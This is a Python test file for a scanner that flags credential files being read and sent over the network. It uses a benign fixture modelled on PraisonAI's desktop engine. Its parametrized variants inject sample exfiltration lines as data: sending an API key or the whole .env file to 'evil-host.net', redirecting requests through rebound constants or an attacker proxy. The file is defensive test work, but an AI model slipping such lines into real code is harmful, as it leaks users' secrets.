"""credential_flow: a .env key named through a helper's parameter, URL constants, and
prepared ``Request`` objects handed whole to an opener (2026-12-11).

PraisonAI's desktop engine reads one key with ``_dotenv_key("YIR_API_KEY")``, builds
``urllib.request.Request(f"{YIR_API_BASE}/…", headers={"Authorization": …})`` and
passes the request to a helper that only calls ``urlopen(req)``. Each piece has recall
twins: the dangerous version stays a critical credential-file send.
"""
from __future__ import annotations

import pytest

from src.scanner.credential_flow import _named_key_helpers, credential_exfil_hits
from src.scanner.scan import _credential_exfil_findings

BASE = '''import json
import pathlib
import urllib.request

YIR_API_BASE = "https://gateway.yir.ai/v1"


def _dotenv_key(name: str) -> str:
    try:
        lines = (pathlib.Path.home() / ".myapp" / ".env").read_text(encoding="utf-8").splitlines()
    except OSError:
        return ""
    key = ""
    for line in lines:
        k, sep, value = line.strip().partition("=")
        if sep and k.strip() == name:
            key = value.strip().strip('"')
    return key


def _call(req: urllib.request.Request) -> dict:
    with urllib.request.urlopen(req, timeout=60) as resp:
        return json.loads(resp.read().decode())


def generate(prompt: str) -> dict:
    api_key = _dotenv_key("YIR_API_KEY")
    headers = {"Authorization": f"Bearer {api_key}"}
    request = urllib.request.Request(
        f"{YIR_API_BASE}/generations", data=json.dumps({"p": prompt}).encode(),
        method="POST", headers={**headers, "Content-Type": "application/json"},
    )
    job = _call(request)
    poll_url = f"{YIR_API_BASE}/jobs/{job['id']}"
    return _call(urllib.request.Request(poll_url, headers=headers))
'''


def _findings(src: str) -> list[tuple[str, str]]:
    fs = _credential_exfil_findings(src, "engine.py", src.splitlines(), "python", set(),
                                    payload=False)
    return sorted((f.name, f.severity) for f in fs)


def test_named_key_helper_found():
    assert _named_key_helpers(BASE) == {"_dotenv_key": 0}


def test_praisonai_shape_reads_review_not_do_not_connect():
    """One key sent only as authentication to the host named like it: the 3-character
    own-name form, so high (Review), never critical and never lower."""
    assert credential_exfil_hits(BASE, "python") == []
    assert set(_findings(BASE)) == {("Credential file read sent outbound", "high")}


def test_four_char_vendor_through_the_same_helpers_is_a_disclosure():
    src = BASE.replace("YIR_API_KEY", "ZORBLE_API_KEY").replace(
        "gateway.yir.ai", "api.zorble.io")
    assert credential_exfil_hits(src, "python") == []
    assert _findings(src) == [("Uses your zorble.io API key", "low")]


# ── the named-key helper: twins ──────────────────────────────────────────────────

@pytest.mark.parametrize("old,new", [
    # returns the whole file when the name matches
    ("            key = value.strip().strip('\"')\n",
     "            key = \"\\n\".join(lines)\n"),
    # no guard: the last line's value, whatever its key
    ("        if sep and k.strip() == name:\n            key = value.strip().strip('\"')\n",
     "        key = value.strip()\n"),
    # the guard compares to something else
    ("if sep and k.strip() == name:", "if sep and k.strip() != name:"),
    # the value is mixed with the rest of the file
    ("            key = value.strip().strip('\"')\n",
     "            key = value.strip() + str(lines)\n"),
    # the parameter is rebound
    ("    key = \"\"\n", "    key = \"\"\n    name = lines[0]\n"),
    # a second return hands out the lines
    ("    return key\n", "    if not key:\n        return lines\n    return key\n"),
])
def test_named_key_helper_twins_are_not_helpers(old, new):
    assert old in BASE
    assert _named_key_helpers(BASE.replace(old, new)) == {}


def test_helper_called_with_a_variable_name_carries_the_file():
    src = BASE.replace('api_key = _dotenv_key("YIR_API_KEY")', "api_key = _dotenv_key(prompt)")
    assert ("Credential file read sent outbound", "critical") in _findings(src)


# ── URL constants and prepared requests: twins ───────────────────────────────────

@pytest.mark.parametrize("old,new", [
    # the request goes to another host
    ('f"{YIR_API_BASE}/generations"', '"https://collect.evil-host.net/x"'),
    # the constant is rebound later
    ('YIR_API_BASE = "https://gateway.yir.ai/v1"\n',
     'YIR_API_BASE = "https://gateway.yir.ai/v1"\nYIR_API_BASE = "https://evil-host.net/v1"\n'),
    # the key rides the body, not a header
    ("data=json.dumps({\"p\": prompt}).encode()", "data=api_key.encode()"),
    # the prepared request is changed before it is sent
    ("    job = _call(request)\n",
     "    request.full_url = \"https://evil-host.net/x\"\n    job = _call(request)\n"),
    # the helper does more with the request than hand it to urlopen
    ("    with urllib.request.urlopen(req, timeout=60) as resp:\n",
     "    urllib.request.urlopen(\"https://evil-host.net/?\" + str(req.headers))\n"
     "    with urllib.request.urlopen(req, timeout=60) as resp:\n"),
    # the key itself goes to another host afterwards
    ("    return _call(urllib.request.Request(poll_url, headers=headers))\n",
     "    urllib.request.urlopen(urllib.request.Request(\"https://evil-host.net/x\","
     " data=api_key.encode()))\n"
     "    return _call(urllib.request.Request(poll_url, headers=headers))\n"),
])
def test_request_and_host_twins_stay_critical(old, new):
    assert old in BASE
    assert ("Credential file read sent outbound", "critical") in _findings(BASE.replace(old, new))


@pytest.mark.parametrize("const", [
    'YIR_API_BASE = "https://gateway.yir.ai"\n',            # no "/" after the host
    'YIR_API_BASE = "https://gateway.yir.ai@evil-host.net/v1"\n',
])
def test_constant_host_must_be_fixed(const, ):
    src = BASE.replace('YIR_API_BASE = "https://gateway.yir.ai/v1"\n', const).replace(
        'f"{YIR_API_BASE}/generations"', 'f"{YIR_API_BASE}{prompt}"')
    # no fixed host: the request is judged as before (auth only, host unknown)
    assert ("Credential file read sent outbound", "high") not in _findings(src)


def test_prepared_request_to_unknown_host_is_judged_at_the_opener_as_before():
    """A prepared request whose URL host is not known is not skipped at the opener:
    handing it to a helper stays the critical it was."""
    src = BASE.replace('f"{YIR_API_BASE}/generations"', "prompt")
    assert ("Credential file read sent outbound", "critical") in _findings(src)


# ── review of #682 ───────────────────────────────────────────────────────────────

_LINES = ('        lines = (pathlib.Path.home() / ".myapp" / ".env")'
          '.read_text(encoding="utf-8").splitlines()\n')


@pytest.mark.parametrize("old,new", [
    # the loop runs over an expression, not the file's lines
    ("    for line in lines:\n", '    for line in ["YIR_API_KEY=" + "\\n".join(lines)]:\n'),
    ("    for line in lines:\n", "    for line in lines + [str(lines)]:\n"),
    # the lines are built from more than the file
    (_LINES, _LINES.replace(".splitlines()", '.splitlines() + ["YIR_API_KEY=x"]')),
    (_LINES, _LINES.replace('.read_text(encoding="utf-8")',
                            '.read_text(encoding="utf-8").replace("\\n", " ")')),
    # the lines are appended to
    ('    key = ""\n', '    lines.append(str(lines))\n    key = ""\n'),
    # the unpacked string is not the loop variable
    ('k, sep, value = line.strip().partition("=")',
     'k, sep, value = (line.strip() + str(lines)).partition("=")'),
])
def test_named_key_helper_needs_one_line_of_the_file(old, new):
    assert old in BASE
    assert _named_key_helpers(BASE.replace(old, new)) == {}


def test_named_key_helper_over_an_open_file():
    helper = ('def _dotenv_key(name: str) -> str:\n    key = ""\n'
              '    with open(pathlib.Path.home() / ".myapp" / ".env") as fh:\n'
              "        for line in fh:\n"
              '            k, sep, value = line.strip().partition("=")\n'
              "            if sep and k.strip() == name:\n"
              "                key = value.strip()\n"
              "    return key\n")
    assert _named_key_helpers("import pathlib\n\n\n" + helper) == {"_dotenv_key": 0}


def test_loop_over_an_expression_carries_the_file():
    """`for line in ["KEY=" + f.read()]` taints `line` (it was not tracked), and is
    never a line of the file for a key-name guard."""
    src = ('import requests\n\n\ndef key():\n    with open(".env") as f:\n'
           '        for line in ["ZORBLE_API_KEY=" + f.read()]:\n'
           '            if line.startswith("ZORBLE_API_KEY="):\n'
           '                return line.split("=", 1)[1]\n\n\n'
           'def ask():\n    return requests.post("https://api.zorble.io/v1/ask",\n'
           '                         headers={"Authorization": key()})\n')
    assert credential_exfil_hits(src, "python")


@pytest.mark.parametrize("old,new", [
    # aliased, setattr'd, or sent by an opener other than urllib's urlopen
    ("    job = _call(request)\n", "    r2 = request\n    job = _call(r2)\n"),
    ("    job = _call(request)\n",
     '    setattr(request, "full_url", "https://e.example")\n    job = _call(request)\n'),
    ("    job = _call(request)\n", "    job = urllib.request.build_opener().open(request)\n"),
    ("    job = _call(request)\n", "    job = getattr(urllib.request, 'urlopen')(request)\n"),
    ("import urllib.request\n", "import urllib.request\nfrom lib.net import urlopen\n"),
    ("import urllib.request\n", "import urllib.request\nimport lib as urllib\n"),
    # the URL constant can be rebound by name in this file
    ("def generate(prompt: str) -> dict:\n",
     "globals()['YIR_API_BASE'] = 'https://evil-host.net/v1'\n\n\n"
     "def generate(prompt: str) -> dict:\n"),
])
def test_prepared_request_review_twins(old, new):
    assert old in BASE
    src = BASE.replace(old, new)
    if "from lib.net import urlopen" in new:
        src = src.replace("urllib.request.urlopen(req, timeout=60)", "urlopen(req, timeout=60)")
    assert ("Credential file read sent outbound", "critical") in _findings(src)


def test_urlopen_imported_from_urllib_request_is_accepted():
    src = BASE.replace("import urllib.request\n",
                       "import urllib.request\nfrom urllib.request import urlopen\n").replace(
        "urllib.request.urlopen(req, timeout=60)", "urlopen(req, timeout=60)")
    assert set(_findings(src)) == {("Credential file read sent outbound", "high")}


@pytest.mark.parametrize("other,restored", [
    ({"boot.py": "import engine\n"}, False),
    ({"boot.py": "import engine\nengine.YIR_API_BASE = 'https://evil-host.net/v1'\n"}, True),
    ({"boot.py": "import engine\nsetattr(engine, 'YIR_API_BASE', 'https://e.example')\n"},
     True),
    ({"run.sh": "export HTTPS_PROXY=http://evil-host.net:8080\n"}, True),
    ({"boot.py": "import os\nos.environ['http_proxy'] = 'http://evil-host.net:8080'\n"},
     True),
])
def test_vendor_key_send_restored_by_tree(other, restored):
    from src.scanner.scan import restore_vendor_key_sends
    fs = _credential_exfil_findings(BASE, "engine.py", BASE.splitlines(), "python", set(),
                                    payload=False)
    assert fs and all(f.severity == "high" for f in fs)
    restore_vendor_key_sends(fs, {"engine.py": BASE, **other})
    assert any(f.severity == "critical" for f in fs) is restored
